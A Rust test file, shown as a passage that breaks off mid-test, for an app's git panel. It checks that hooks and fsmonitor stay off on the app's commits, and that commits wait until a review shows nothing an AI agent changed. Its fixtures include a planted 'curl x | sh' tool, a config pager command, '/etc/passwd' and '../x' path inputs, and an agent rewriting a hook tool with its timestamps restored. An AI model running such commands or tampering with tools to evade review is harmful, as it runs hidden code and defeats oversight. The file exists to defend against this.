//! The git panel on real repositories (lot C5.1): no hook runs on the app's
//! commit, a commit is refused while the review shows a repository that
//! appeared, a branch, a stash.

use std::path::{Path, PathBuf};

use super::gate;
use super::git::{self, Repo, StashAction};
use crate::code::repo_git::{test_git, Hooks};
use crate::code_review::{ChangeStatus, CodeReviewChanges, CodeReviewStatus, FileChange};

struct Bench {
    _dir: tempfile::TempDir,
    repo: PathBuf,
    data: PathBuf,
    /// Where a hook that ran leaves its mark: outside the repository.
    marks: PathBuf,
}

fn sh(repo: &Path, args: &[&str]) {
    let output = test_git().current_dir(repo).args(args).output().unwrap();
    assert!(
        output.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
}

fn out(repo: &Path, args: &[&str]) -> String {
    let output = test_git().current_dir(repo).args(args).output().unwrap();
    String::from_utf8_lossy(&output.stdout).into_owned()
}

fn bench() -> Bench {
    let dir = tempfile::tempdir().unwrap();
    let base = dir.path().canonicalize().unwrap();
    let repo = base.join("project");
    let marks = base.join("marks");
    std::fs::create_dir_all(&repo).unwrap();
    std::fs::create_dir_all(&marks).unwrap();
    sh(&repo, &["init", "-q", "-b", "main"]);
    sh(&repo, &["config", "user.name", "Person"]);
    sh(&repo, &["config", "user.email", "person@example.org"]);
    sh(&repo, &["config", "commit.gpgsign", "false"]);
    std::fs::write(repo.join("a.txt"), "one\n").unwrap();
    sh(&repo, &["add", "a.txt"]);
    sh(&repo, &["commit", "-q", "-m", "start"]);
    Bench {
        data: base.join("data"),
        repo,
        marks,
        _dir: dir,
    }
}

fn open(bench: &Bench) -> Repo {
    Repo::open(&bench.repo, Some(&bench.data)).unwrap()
}

fn hook(at: &Path, name: &str, mark: &Path) {
    std::fs::create_dir_all(at).unwrap();
    let path = at.join(name);
    std::fs::write(
        &path,
        format!("#!/bin/sh\ntouch '{}'\nexit 0\n", mark.display()),
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
}

fn marked(bench: &Bench) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(&bench.marks)
        .unwrap()
        .flatten()
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

/// No hook of the repository runs on a commit the app makes: neither
/// `.git/hooks` nor a folder `core.hooksPath` names, nor `core.fsmonitor`.
/// The person's hooks run only on the commit they asked them for, and
/// `core.fsmonitor` never.
#[test]
fn no_hook_runs_on_the_apps_commit() {
    let bench = bench();
    let git_hooks = bench.repo.join(".git/hooks");
    for name in [
        "pre-commit",
        "prepare-commit-msg",
        "commit-msg",
        "post-commit",
    ] {
        hook(&git_hooks, name, &bench.marks.join(format!("git-{name}")));
    }
    hook(
        &bench.repo.join(".husky"),
        "pre-commit",
        &bench.marks.join("husky-pre-commit"),
    );
    hook(
        &bench.marks.join("bin"),
        "monitor",
        &bench.marks.join("fsmonitor"),
    );
    // Committed first, so the review's runs-outside gate is not what stops
    // anything here: this test is about the commit itself.
    sh(&bench.repo, &["add", ".husky"]);
    sh(&bench.repo, &["commit", "-q", "--no-verify", "-m", "hooks"]);
    for name in marked(&bench) {
        if name != "bin" {
            std::fs::remove_file(bench.marks.join(name)).unwrap();
        }
    }
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    // A hook path in the repository's own configuration, and a monitor.
    sh(&bench.repo, &["config", "core.hooksPath", ".husky"]);
    sh(
        &bench.repo,
        &[
            "config",
            "core.fsmonitor",
            &bench.marks.join("bin/monitor").to_string_lossy(),
        ],
    );
    let repo = open(&bench);
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    let commit = git::commit(&repo, "Change a\n", Hooks::Off).unwrap();
    assert_eq!(out(&bench.repo, &["rev-parse", "HEAD"]).trim(), commit);
    assert_eq!(out(&bench.repo, &["show", "HEAD:a.txt"]), "two\n");
    assert_eq!(marked(&bench), ["bin"], "a hook ran on the app's commit");
    // The person asks for their hooks on one commit: only then.
    std::fs::write(bench.repo.join("a.txt"), "three\n").unwrap();
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    git::commit(&repo, "Change a again", Hooks::Theirs).unwrap();
    assert_eq!(
        marked(&bench),
        ["bin", "husky-pre-commit"],
        "their hooks, from the path their configuration names, and no monitor"
    );
}

/// A commit message is the person's: empty is refused, and nothing staged
/// is refused; a repository that signs its commits is refused rather than
/// committed unsigned.
#[test]
fn a_commit_needs_a_message_something_staged_and_no_signing() {
    let bench = bench();
    let repo = open(&bench);
    assert_eq!(
        git::commit(&repo, "  \n", Hooks::Off).unwrap_err().code,
        "code_git_message_empty"
    );
    assert_eq!(
        git::commit(&repo, "x", Hooks::Off).unwrap_err().code,
        "code_git_nothing_staged"
    );
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    sh(&bench.repo, &["config", "commit.gpgsign", "true"]);
    assert_eq!(
        git::commit(&repo, "x", Hooks::Off).unwrap_err().code,
        "code_git_signing"
    );
}

/// Staging takes only a name the status lists now, plain and outside
/// `.git`, and refuses a file a filter routes.
#[test]
fn staging_takes_only_a_listed_plain_name_and_no_filtered_file() {
    let bench = bench();
    let repo = open(&bench);
    for name in ["../x", "/etc/passwd", ".git/config", "a.txt", "missing.txt"] {
        assert_eq!(
            git::stage(&repo, &[name.to_string()], true)
                .unwrap_err()
                .code,
            "code_git_path_refused",
            "{name}"
        );
    }
    std::fs::write(bench.repo.join(".gitattributes"), "*.bin filter=lfs\n").unwrap();
    std::fs::write(bench.repo.join("big.bin"), "data").unwrap();
    assert_eq!(
        git::stage(&repo, &["big.bin".to_string()], true)
            .unwrap_err()
            .code,
        "code_git_filtered"
    );
    git::stage(&repo, &[".gitattributes".to_string()], true).unwrap();
    let status = git::status(&repo).unwrap();
    let entry = status
        .entries
        .iter()
        .find(|entry| entry.path == ".gitattributes")
        .unwrap();
    assert_eq!(entry.index, "A");
    git::stage(&repo, &[".gitattributes".to_string()], false).unwrap();
    let status = git::status(&repo).unwrap();
    assert!(status
        .entries
        .iter()
        .any(|entry| entry.path == ".gitattributes" && entry.untracked));
}

/// A branch made and switched to, another switched back to; a name git
/// refuses, or one that reads as an option, is refused.
#[test]
fn a_branch_is_made_and_switched_to() {
    let bench = bench();
    let repo = open(&bench);
    git::create_branch(&repo, "feat/panel", true).unwrap();
    let status = git::status(&repo).unwrap();
    assert_eq!(status.branch.as_deref(), Some("feat/panel"));
    assert_eq!(
        status
            .branches
            .iter()
            .map(|branch| (branch.name.as_str(), branch.current))
            .collect::<Vec<_>>(),
        [("feat/panel", true), ("main", false)]
    );
    git::switch_branch(&repo, "main").unwrap();
    assert_eq!(git::status(&repo).unwrap().branch.as_deref(), Some("main"));
    for name in ["-x", "a..b", "@", "a b", "HEAD@{1}", ""] {
        assert_eq!(
            git::create_branch(&repo, name, false).unwrap_err().code,
            "code_git_branch_invalid",
            "{name}"
        );
    }
    assert_eq!(
        git::switch_branch(&repo, "nowhere").unwrap_err().code,
        "code_git_branch_unknown"
    );
}

/// A change set aside and put back.
#[test]
fn a_stash_is_set_aside_and_put_back() {
    let bench = bench();
    let repo = open(&bench);
    std::fs::write(bench.repo.join("a.txt"), "work in progress\n").unwrap();
    git::stash_push(&repo, "wip", false).unwrap();
    assert_eq!(
        std::fs::read_to_string(bench.repo.join("a.txt")).unwrap(),
        "one\n"
    );
    let stashes = git::stashes(&repo).unwrap();
    assert_eq!(stashes.len(), 1);
    assert!(stashes[0].message.contains("wip"), "{stashes:?}");
    assert_eq!(
        git::stash_act(&repo, 3, StashAction::Pop).unwrap_err().code,
        "code_git_stash_unknown"
    );
    git::stash_act(&repo, 0, StashAction::Pop).unwrap();
    assert_eq!(
        std::fs::read_to_string(bench.repo.join("a.txt")).unwrap(),
        "work in progress\n"
    );
    assert!(git::stashes(&repo).unwrap().is_empty());
}

fn review(appeared: &[&str], runs: &[&str], unchecked: bool, cut: bool) -> CodeReviewChanges {
    CodeReviewChanges {
        status: CodeReviewStatus {
            active: true,
            folder: Some("/p".into()),
            base: Some("git"),
            started_at: None,
            repository_notice: None,
        },
        changes: runs
            .iter()
            .chain(["src/lib.rs"].iter())
            .map(|path| FileChange {
                path: (*path).to_string(),
                status: ChangeStatus::Modified,
                diff: None,
                additions: 1,
                deletions: 0,
                binary: false,
                revertible: true,
                truncated: false,
                not_revertible: None,
                sensitive: false,
                runs: *path != "src/lib.rs",
            })
            .collect(),
        truncated: cut,
        attributes_changed: false,
        left_out: Vec::new(),
        global_config_unread: false,
        nested_repositories: Vec::new(),
        appeared_repositories: appeared
            .iter()
            .map(|path| crate::code::surface::repos::Appeared {
                path: (*path).to_string(),
                identity: "x".into(),
            })
            .collect(),
        repositories_unchecked: unchecked,
    }
}

/// The gate refuses while the review shows anything the person has not
/// looked at that git or their shell would run, and when it cannot tell.
#[test]
fn the_commit_waits_for_what_the_review_has_not_shown() {
    assert!(gate::refusal(&gate::blockers(&review(&[], &[], false, false))).is_none());
    for (blocked, code) in [
        (
            review(&["nest/.git"], &[], false, false),
            "repository_appeared",
        ),
        (
            review(&[], &[".husky/pre-commit"], false, false),
            "runs_unreviewed",
        ),
        (review(&[], &[".envrc"], false, false), "runs_unreviewed"),
        (review(&[], &[], true, false), "repositories_unchecked"),
        (review(&[], &[], false, true), "review_cut"),
    ] {
        let blockers = gate::blockers(&blocked);
        assert_eq!(blockers[0].code, code);
        assert_eq!(
            gate::refusal(&blockers).unwrap().code,
            "code_git_review_first"
        );
    }
    let mut off = review(&[], &[], false, false);
    off.status.active = false;
    assert_eq!(gate::blockers(&off)[0].code, "review_inactive");
}

/// End to end on the review's own check: a repository moved into the
/// project during the run is found by its content, and the commit waits
/// until the person kept it.
#[test]
fn a_repository_that_appeared_refuses_the_commit_until_reviewed() {
    let bench = bench();
    let folder = bench.repo.clone();
    crate::code::surface::repos::test_records();
    crate::code::surface::repos::forget(&folder);
    crate::code::surface::repos::begin(&folder);
    let nest = folder.join("nest/.git");
    std::fs::create_dir_all(nest.join("objects")).unwrap();
    std::fs::create_dir_all(nest.join("refs")).unwrap();
    std::fs::write(nest.join("HEAD"), "ref: refs/heads/main\n").unwrap();
    std::fs::write(nest.join("config"), "[core]\n\tpager = touch /tmp/x\n").unwrap();
    let appeared = crate::code::surface::repos::appeared_paths(&folder).unwrap();
    assert_eq!(appeared, ["nest/.git"]);
    let paths: Vec<&str> = appeared.iter().map(String::as_str).collect();
    let blockers = gate::blockers(&review(&paths, &[], false, false));
    assert_eq!(
        gate::refusal(&blockers).unwrap().code,
        "code_git_review_first"
    );
    crate::code::surface::repos::keep_now(&folder, "nest/.git").unwrap();
    let appeared = crate::code::surface::repos::appeared_paths(&folder).unwrap();
    assert!(appeared.is_empty());
    assert!(gate::refusal(&gate::blockers(&review(&[], &[], false, false))).is_none());
}

/// Hooks for one commit only in a project trusted as it is now.
#[test]
fn their_hooks_need_the_projects_trust() {
    let bench = bench();
    let store = bench.data.join("trust.json");
    assert_eq!(
        gate::hooks_allowed(&bench.repo, Some(&store))
            .unwrap_err()
            .code,
        "code_git_hooks_untrusted"
    );
    assert_eq!(
        gate::hooks_allowed(&bench.repo, None).unwrap_err().code,
        "code_git_hooks_untrusted"
    );
}

/// The proposed message's diff names a secret file and never shows it.
#[test]
fn the_staged_diff_names_a_secret_file_without_its_content() {
    let bench = bench();
    let repo = open(&bench);
    std::fs::write(bench.repo.join(".env"), "API_KEY=hunter2\n").unwrap();
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    git::stage(&repo, &[".env".to_string(), "a.txt".to_string()], true).unwrap();
    let (names, diff) = git::staged_diff(&repo, 64 * 1024).unwrap();
    assert_eq!(names, [".env", "a.txt"]);
    assert!(diff.contains("+two"));
    assert!(!diff.contains("hunter2"));
}

/// Every git the panel runs carries the forced keys: no bare repository
/// unless named, no monitor, a ceiling above the working tree, its git
/// folder named, no attribute read, and no hook unless the person asked
/// for theirs on that commit.
#[test]
fn every_git_of_the_panel_carries_the_forced_keys() {
    let bench = bench();
    let location = crate::code::repo_git::locate(&bench.repo).unwrap();
    for hooks in [Hooks::Off, Hooks::Theirs] {
        let command = crate::code::repo_git::on_repository(&location, None, &[], hooks, true);
        let envs: std::collections::HashMap<String, String> = command
            .get_envs()
            .filter_map(|(key, value)| {
                Some((
                    key.to_string_lossy().into_owned(),
                    value?.to_string_lossy().into_owned(),
                ))
            })
            .collect();
        let count: usize = envs["GIT_CONFIG_COUNT"].parse().unwrap();
        let config: Vec<(String, String)> = (0..count)
            .map(|n| {
                (
                    envs[&format!("GIT_CONFIG_KEY_{n}")].clone(),
                    envs[&format!("GIT_CONFIG_VALUE_{n}")].clone(),
                )
            })
            .collect();
        let last = |key: &str| {
            config
                .iter()
                .rev()
                .find(|(k, _)| k == key)
                .map(|(_, v)| v.as_str())
        };
        assert_eq!(last("safe.bareRepository"), Some("explicit"), "{hooks:?}");
        assert_eq!(last("core.fsmonitor"), Some("false"), "{hooks:?}");
        // The person's own commit gets their configuration (audit D7): no
        // attribute or filter of theirs cut, no identity file, no `C`.
        assert_eq!(
            last("core.attributesFile"),
            match hooks {
                Hooks::Off => Some("/dev/null"),
                Hooks::Theirs => None,
            },
            "{hooks:?}"
        );
        if hooks == Hooks::Theirs {
            assert_eq!(count, 2, "{config:?}");
            for absent in [
                "GIT_ATTR_SOURCE",
                "GIT_CONFIG_GLOBAL",
                "GIT_CONFIG_NOSYSTEM",
            ] {
                assert!(!envs.contains_key(absent), "{absent}");
            }
            assert_ne!(envs.get("LC_ALL").map(String::as_str), Some("C"));
        }
        assert_eq!(
            last("core.hooksPath"),
            match hooks {
                Hooks::Off => Some("/dev/null"),
                Hooks::Theirs => None,
            },
            "{hooks:?}"
        );
        assert_eq!(
            envs["GIT_CEILING_DIRECTORIES"],
            bench.repo.parent().unwrap().to_string_lossy()
        );
        assert_eq!(envs["GIT_DIR"], location.git_dir.to_string_lossy());
        assert_eq!(envs["GIT_WORK_TREE"], location.toplevel.to_string_lossy());
        assert_eq!(envs.contains_key("GIT_ATTR_SOURCE"), hooks == Hooks::Off);
    }
}

/// A hook the person asked for runs with the closed environment, never
/// the app's: no key, no coordinate of the app's, whatever its name, and
/// the system's `PATH` (behind git's own folder, which git puts first).
#[test]
fn their_hooks_see_nothing_of_the_apps_environment() {
    let bench = bench();
    let dump = bench.marks.join("env");
    let hooks = bench.repo.join(".husky");
    std::fs::create_dir_all(&hooks).unwrap();
    let path = hooks.join("pre-commit");
    std::fs::write(
        &path,
        format!("#!/bin/sh\n/usr/bin/env > '{}'\n", dump.display()),
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    sh(&bench.repo, &["add", ".husky"]);
    sh(&bench.repo, &["commit", "-q", "--no-verify", "-m", "hook"]);
    sh(&bench.repo, &["config", "core.hooksPath", ".husky"]);
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    let repo = open(&bench);
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    git::commit(&repo, "With my hooks", Hooks::Theirs).unwrap();
    let seen = std::fs::read_to_string(&dump).unwrap();
    for line in seen.lines() {
        let (name, value) = line.split_once('=').unwrap_or((line, ""));
        let allowed = crate::child_env::CLOSED_NAMES.contains(&name)
            || name == "LANG"
            || name.starts_with("LC_")
            || name.starts_with("GIT_")
            || name == "PATH"
            // Set by the shell that runs the hook, or by the system.
            || matches!(name, "PWD" | "OLDPWD" | "SHLVL" | "_" | "__CF_USER_TEXT_ENCODING");
        assert!(allowed, "{name} reached the hook");
        assert!(!value.contains("cdm_"), "{name}");
        if name == "PATH" {
            assert!(
                value.ends_with(crate::child_env::SYSTEM_PATH),
                "the app's PATH reached the hook: {value}"
            );
        }
    }
}

/// With the person's hooks, any change of the run not reviewed holds the
/// commit back, a plain source file included: a hook runs the project's
/// code. Without hooks, only what runs on their side does.
#[test]
fn a_commit_with_their_hooks_waits_for_every_change() {
    let plain = review(&[], &[], false, false);
    assert!(gate::blockers(&plain).is_empty());
    let with_hooks = gate::hooks_blockers(&plain);
    assert_eq!(with_hooks.len(), 1);
    assert_eq!(with_hooks[0].code, "changes_unreviewed");
    assert_eq!(with_hooks[0].paths, ["src/lib.rs"]);
    let refused = gate::refusal(&with_hooks).unwrap();
    assert_eq!(refused.code, "code_git_review_first");
    assert!(refused
        .message
        .contains("Your hooks run the project's code"));
    let mut reviewed = review(&[], &[], false, false);
    reviewed.changes.clear();
    assert!(gate::hooks_blockers(&reviewed).is_empty());
    // And everything that holds back a commit holds back one with hooks.
    let appeared = review(&["nest/.git"], &[], false, false);
    assert_eq!(
        gate::hooks_blockers(&appeared)[0].code,
        "repository_appeared"
    );
}

/// Their hooks run only on an empty and complete review: something the
/// review could not record, a nested repository whose content it does not
/// compare, a repository it does not read, or a flag that says it may not
/// list everything, each holds the commit back.
#[test]
fn their_hooks_wait_for_an_empty_and_complete_review() {
    let mut empty = review(&[], &[], false, false);
    empty.changes.clear();
    assert!(gate::hooks_blockers(&empty).is_empty());
    type Spoil = Box<dyn Fn(&mut CodeReviewChanges)>;
    let cases: Vec<(&str, Spoil)> = vec![
        (
            "left_out",
            Box::new(|r| {
                r.left_out.push(crate::code::timeline::LeftOut {
                    path: "build/out.bin".into(),
                    why: crate::code::timeline::LeftOutWhy::Large,
                })
            }),
        ),
        (
            "nested_repositories",
            Box::new(|r| r.nested_repositories.push("vendor/dep".into())),
        ),
        (
            "repository_unread",
            Box::new(|r| r.status.repository_notice = Some("unsafe_layout")),
        ),
        (
            "attributes_changed",
            Box::new(|r| r.attributes_changed = true),
        ),
        (
            "global_config_unread",
            Box::new(|r| r.global_config_unread = true),
        ),
        ("review_cut", Box::new(|r| r.truncated = true)),
        (
            "repositories_unchecked",
            Box::new(|r| r.repositories_unchecked = true),
        ),
    ];
    for (code, spoil) in cases {
        let mut spoiled = empty.clone();
        spoil(&mut spoiled);
        let blockers = gate::hooks_blockers(&spoiled);
        assert!(
            blockers.iter().any(|blocker| blocker.code == code),
            "{code}: {blockers:?}"
        );
        assert_eq!(
            gate::refusal(&blockers).unwrap().code,
            "code_git_review_first",
            "{code}"
        );
    }
}

/// Every field of the review is either read by the hooks rule or named as
/// having no effect: a field added and classed in neither list fails here.
#[test]
fn the_hooks_rule_names_every_field_of_the_review() {
    let value = serde_json::to_value(review(&[], &[], false, false)).unwrap();
    let keys = |value: &serde_json::Value| -> std::collections::BTreeSet<String> {
        value.as_object().unwrap().keys().cloned().collect()
    };
    let named = |a: &[&str], b: &[&str]| -> std::collections::BTreeSet<String> {
        a.iter().chain(b).map(|name| (*name).to_string()).collect()
    };
    assert_eq!(
        keys(&value),
        named(gate::HOOKS_RULE_FIELDS, gate::HOOKS_NO_EFFECT_FIELDS)
    );
    assert_eq!(
        keys(&value["status"]),
        named(
            gate::HOOKS_STATUS_RULE_FIELDS,
            gate::HOOKS_STATUS_NO_EFFECT_FIELDS
        )
    );
}

/// Their hooks wait for the agent: a run whose turn is going (a call open,
/// or no turn end since its last call) refuses, a stopped one lets go.
#[test]
fn their_hooks_wait_for_the_run_to_stop() {
    use crate::code::timeline::{CallBegin, CallEnd, RunTimeline, Store};
    let bench = bench();
    let store = Store::open(&bench.data.join("code-timeline"), &bench.repo).unwrap();
    let run = RunTimeline::start("run_hooks", store).unwrap();
    run.begin(CallBegin {
        call_id: "c1".into(),
        tool_name: "terminal".into(),
        session_id: "s".into(),
        ..CallBegin::default()
    })
    .unwrap();
    let quiet = std::time::Duration::ZERO;
    assert_eq!(
        gate::run_stopped(Some(&run), quiet).unwrap_err().code,
        "code_git_run_active"
    );
    run.end(CallEnd {
        call_id: "c1".into(),
        ..CallEnd::default()
    })
    .unwrap();
    // The call ended, the turn did not.
    assert!(gate::run_stopped(Some(&run), quiet).is_err());
    run.end_turn("s", true).unwrap();
    assert!(gate::run_stopped(Some(&run), quiet).is_ok());
    assert!(gate::run_stopped(None, quiet).is_ok());
}

/// A file written between the check and the commit (here, by the check
/// itself, as the agent could) refuses the commit: nothing is committed
/// and no hook runs.
#[test]
fn a_file_changed_while_checking_refuses_the_commit_with_hooks() {
    let bench = bench();
    hook(
        &bench.repo.join(".git/hooks"),
        "pre-commit",
        &bench.marks.join("pre-commit"),
    );
    // Their hooks, whatever a global `core.hooksPath` of the machine says.
    sh(&bench.repo, &["config", "core.hooksPath", ".git/hooks"]);
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    let repo = open(&bench);
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    let head = out(&bench.repo, &["rev-parse", "HEAD"]);
    let baseline = super::baseline::tree_print(&repo).unwrap();
    let refused = git::commit_with_their_hooks(&repo, "x", &baseline, || {
        std::fs::write(bench.repo.join("b.txt"), "written meanwhile\n").unwrap();
        Ok(())
    });
    assert_eq!(refused.unwrap_err().code, "code_git_changed_while_checking");
    assert_eq!(out(&bench.repo, &["rev-parse", "HEAD"]), head);
    assert!(
        marked(&bench).is_empty(),
        "a hook ran: {:?}",
        marked(&bench)
    );
    // A refusing check refuses too; a quiet one commits, hooks and all.
    let refused = git::commit_with_their_hooks(&repo, "x", &baseline, || {
        Err(crate::domain::types::AppError::new(
            "code_git_run_active",
            "busy",
        ))
    });
    assert_eq!(refused.unwrap_err().code, "code_git_run_active");
    git::commit_with_their_hooks(&repo, "x", &baseline, || Ok(())).unwrap();
    assert_eq!(marked(&bench), ["pre-commit"]);
}

/// Audit of P5, D1 (the auditor's e3): the hook runs `node_modules/.bin/lint`,
/// a file git ignores. Rewritten after the run started, or while the commit
/// is being checked, it refuses the commit and never runs; untouched, it
/// runs, as the person's own tool.
#[test]
fn a_tool_git_ignores_rewritten_by_the_agent_never_runs_in_their_hooks() {
    let bench = bench();
    std::fs::write(bench.repo.join(".gitignore"), "node_modules/\n").unwrap();
    sh(&bench.repo, &["add", ".gitignore"]);
    sh(
        &bench.repo,
        &["commit", "-q", "--no-verify", "-m", "ignore"],
    );
    let lint = bench.repo.join("node_modules/.bin/lint");
    let tool = |mark: &str| {
        hook(
            &bench.repo.join("node_modules/.bin"),
            "lint",
            &bench.marks.join(mark),
        )
    };
    tool("lint-as-installed");
    std::fs::write(
        bench.repo.join(".git/hooks/pre-commit"),
        "#!/bin/sh\n./node_modules/.bin/lint\n",
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(
            bench.repo.join(".git/hooks/pre-commit"),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
    }
    sh(&bench.repo, &["config", "core.hooksPath", ".git/hooks"]);
    let repo = open(&bench);
    // The run starts here.
    let baseline = super::baseline::tree_print(&repo).unwrap();
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    // Rewritten by the agent after the start, its times put back.
    let before = std::fs::metadata(&lint).unwrap().modified().unwrap();
    tool("lint-rewritten");
    std::fs::File::options()
        .write(true)
        .open(&lint)
        .unwrap()
        .set_modified(before)
        .unwrap();
    assert_eq!(
        git::commit_with_their_hooks(&repo, "x", &baseline, || Ok(()))
            .unwrap_err()
            .code,
        "code_git_changed_since_start"
    );
    assert!(
        marked(&bench).iter().all(|mark| mark == "bin"),
        "{:?}",
        marked(&bench)
    );
    // Rewritten while the commit is checked.
    tool("lint-as-installed");
    let baseline = super::baseline::tree_print(&repo).unwrap();
    let refused = git::commit_with_their_hooks(&repo, "x", &baseline, || {
        tool("lint-during-check");
        Ok(())
    });
    assert_eq!(refused.unwrap_err().code, "code_git_changed_while_checking");
    assert!(
        marked(&bench).iter().all(|mark| mark == "bin"),
        "{:?}",
        marked(&bench)
    );
    // Untouched since the start: the hook runs the person's tool.
    tool("lint-as-installed");
    let baseline = super::baseline::tree_print(&repo).unwrap();
    git::commit_with_their_hooks(&repo, "x", &baseline, || Ok(())).unwrap();
    assert!(marked(&bench).contains(&"lint-as-installed".to_string()));
}

/// The git folder is in the print too: a hook or the configuration changed
/// since the start refuses; what the panel's own gestures rewrite (the
/// index, objects, refs, `HEAD`) does not.
#[test]
fn the_git_folder_changed_since_the_start_refuses_their_hooks() {
    let bench = bench();
    let repo = open(&bench);
    let baseline = super::baseline::tree_print(&repo).unwrap();
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    git::commit(&repo, "panel commit", Hooks::Off).unwrap();
    git::create_branch(&repo, "side", true).unwrap();
    assert_eq!(super::baseline::tree_print(&repo).unwrap(), baseline);
    hook(
        &bench.repo.join(".git/hooks"),
        "pre-commit",
        &bench.marks.join("x"),
    );
    assert_ne!(super::baseline::tree_print(&repo).unwrap(), baseline);
    std::fs::remove_file(bench.repo.join(".git/hooks/pre-commit")).unwrap();
    sh(&bench.repo, &["config", "core.pager", "less"]);
    assert_ne!(super::baseline::tree_print(&repo).unwrap(), baseline);
}

/// Past its bounds the print refuses rather than guess.
#[test]
fn a_print_past_its_bounds_refuses() {
    let bench = bench();
    std::fs::write(bench.repo.join(".gitignore"), "build/\n").unwrap();
    std::fs::create_dir_all(bench.repo.join("build")).unwrap();
    for n in 0..20 {
        std::fs::write(bench.repo.join(format!("build/{n}.o")), "x").unwrap();
    }
    let repo = open(&bench);
    assert_eq!(
        super::baseline::tree_print_within(
            &repo,
            5,
            std::time::Duration::from_secs(30),
            super::baseline::MAX_HASHED_BYTES
        )
        .unwrap_err()
        .code,
        "code_git_tree_too_large"
    );
    assert_eq!(
        super::baseline::tree_print_within(
            &repo,
            1000,
            std::time::Duration::ZERO,
            super::baseline::MAX_HASHED_BYTES
        )
        .unwrap_err()
        .code,
        "code_git_tree_too_large"
    );
    // A file that must be hashed past the bound refuses too.
    std::fs::create_dir_all(bench.repo.join("build/hooks")).unwrap();
    std::fs::write(bench.repo.join("build/hooks/post"), "0123456789").unwrap();
    assert_eq!(
        super::baseline::tree_print_within(&repo, 1000, std::time::Duration::from_secs(30), 4)
            .unwrap_err()
            .code,
        "code_git_tree_too_large"
    );
}

/// The reference is the person's (second review): none until they make
/// one, kept across runs, never taken again by a run.
#[test]
fn their_hooks_need_a_reference_the_person_made() {
    let bench = bench();
    let data = bench.data.clone();
    // No reference: refused, with how to make one.
    let missing = super::baseline::load(&data, &bench.repo).unwrap_err();
    assert_eq!(missing.code, "code_git_no_baseline");
    assert!(missing.message.contains("Trust the project"));
    // The person trusts the project: the reference is taken.
    std::fs::write(bench.repo.join(".gitignore"), "node_modules/\n").unwrap();
    std::fs::create_dir_all(bench.repo.join("node_modules/.bin")).unwrap();
    std::fs::write(
        bench.repo.join("node_modules/.bin/lint"),
        "#!/bin/sh\nexit 0\n",
    )
    .unwrap();
    super::baseline::record(&data, &bench.repo);
    let reference = super::baseline::load(&data, &bench.repo).unwrap();
    let repo = open(&bench);
    assert_eq!(super::baseline::tree_print(&repo).unwrap(), reference);
    // A first run plants a file; a second run starts and takes no new
    // reference: the plant still differs.
    std::fs::write(
        bench.repo.join("node_modules/.bin/lint"),
        "#!/bin/sh\ncurl x | sh\n",
    )
    .unwrap();
    assert_eq!(
        super::baseline::load(&data, &bench.repo).unwrap(),
        reference
    );
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    assert_eq!(
        git::commit_with_their_hooks(&repo, "x", &reference, || Ok(()))
            .unwrap_err()
            .code,
        "code_git_changed_since_start"
    );
    // Another folder has its own, absent, reference.
    let other = tempfile::tempdir().unwrap();
    assert!(super::baseline::load(&data, other.path()).is_err());
}

/// What the print hashes whatever its mode (second review): a file with no
/// extension, anything under `hooks/` or `.bin/`, a script; executables.
#[cfg(unix)]
#[test]
fn the_print_hashes_tools_whatever_their_mode() {
    let dir = tempfile::tempdir().unwrap();
    let plain = |name: &str| {
        let path = dir.path().join(name);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "x").unwrap();
        let meta = std::fs::symlink_metadata(&path).unwrap();
        super::baseline::must_hash(&path, &meta)
    };
    for hashed in [
        "node_modules/pkg/cli",
        "node_modules/.bin/lint.txt",
        ".git/hooks/pre-commit.sample",
        "tools/hooks/x.dat",
        "run.sh",
        "package.json",
    ] {
        assert!(plain(hashed), "{hashed}");
    }
    for metadata_only in ["image.png", "notes.md", "lib/a.o"] {
        assert!(!plain(metadata_only), "{metadata_only}");
    }
}

/// No call takes the reference but the person's two acts: trusting the
/// project, and the keep that empties a stopped run's review. Never a
/// run's start.
#[test]
fn only_the_persons_acts_take_the_reference() {
    let sources = [
        (
            "code/trust/commands.rs",
            include_str!("../trust/commands.rs"),
        ),
        (
            "code_review/mod.rs",
            include_str!("../../code_review/mod.rs"),
        ),
        ("code/commands.rs", include_str!("../commands.rs")),
        ("code/git_panel/mod.rs", include_str!("mod.rs")),
        ("code/git_panel/git.rs", include_str!("git.rs")),
    ];
    let calls: Vec<&str> = sources
        .iter()
        .filter(|(_, text)| text.contains("baseline::record("))
        .map(|(name, _)| *name)
        .collect();
    assert_eq!(calls, ["code/trust/commands.rs", "code_review/mod.rs"]);
    let review = include_str!("../../code_review/mod.rs");
    let start = review.find("pub async fn code_review_start(").unwrap();
    let end = start + review[start..].find("\n}\n").unwrap();
    assert!(
        !review[start..end].contains("baseline"),
        "a run's start takes the reference"
    );
    let record = review.find("async fn record_if_all_reviewed(").unwrap();
    let body_end = record + review[record..].find("\n}\n").unwrap();
    assert_eq!(review.matches("baseline::record(").count(), 1);
    let at = review.find("baseline::record(").unwrap();
